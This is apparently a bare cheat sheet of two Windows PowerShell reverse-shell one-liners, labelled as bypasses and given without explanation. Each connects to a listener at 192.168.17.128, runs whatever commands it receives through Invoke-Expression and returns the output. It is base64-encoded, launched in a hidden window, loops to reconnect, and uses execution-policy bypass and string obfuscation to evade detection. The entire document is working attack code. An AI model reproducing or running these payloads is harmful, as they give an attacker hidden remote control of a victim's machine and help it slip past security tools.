```
Window reverse shell
Bypasss Reverse Shell PS
$scriptBlock = {while($true){try{$cl=New-Object System.Net.Sockets.TcpClient('192.168.17.128',9003);$st=$cl.GetStream();$rd=New-Object IO.StreamReader($st);$wr=New-Object IO.StreamWriter($st);$wr.AutoFlush=$true;while($cl.Connected){$cmd=$rd.ReadLine();if($cmd -eq 'exit'){break};try{$res=iex $cmd 2>&1|Out-String}catch{$res=$_.Exception.Message};$wr.WriteLine($res);$wr.Flush()};$cl.Close()}catch{Start-Sleep -Seconds 10}Start-Sleep -Seconds 60}};$bytes = [System.Text.Encoding]::Unicode.GetBytes($scriptBlock.ToString());$encodedCommand = [Convert]::ToBase64String($bytes);Start-Process powershell -ArgumentList "-NoProfile", "-WindowStyle", "Hidden", "-EncodedCommand", $encodedCommand

Bypasss Reverse Shell CMD
powershell -NoProfile -ExecutionPolicy Bypass -Command "$s={while($true){try{$cl=New-Object Net.Sockets.TcpClient('192.168.17.128',9006);$st=$cl.GetStream();$r=New-Object IO.StreamReader($st);$w=New-Object IO.StreamWriter($st);$w.AutoFlush=$true;while($cl.Connected){$d=$r.ReadLine();if($d -eq 'exit'){break};try{$out=(I`EX $d 2>&1 | Out-String)}catch{$out=$_.Exception.Message}$w.WriteLine($out);$w.Flush()};$cl.Close()}catch{Start-Sleep 10}Start-Sleep 60}};$enc=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($s.ToString()));Start-Process powershell -ArgumentList '-NoP','-W','Hidden','-Enc',$enc"
```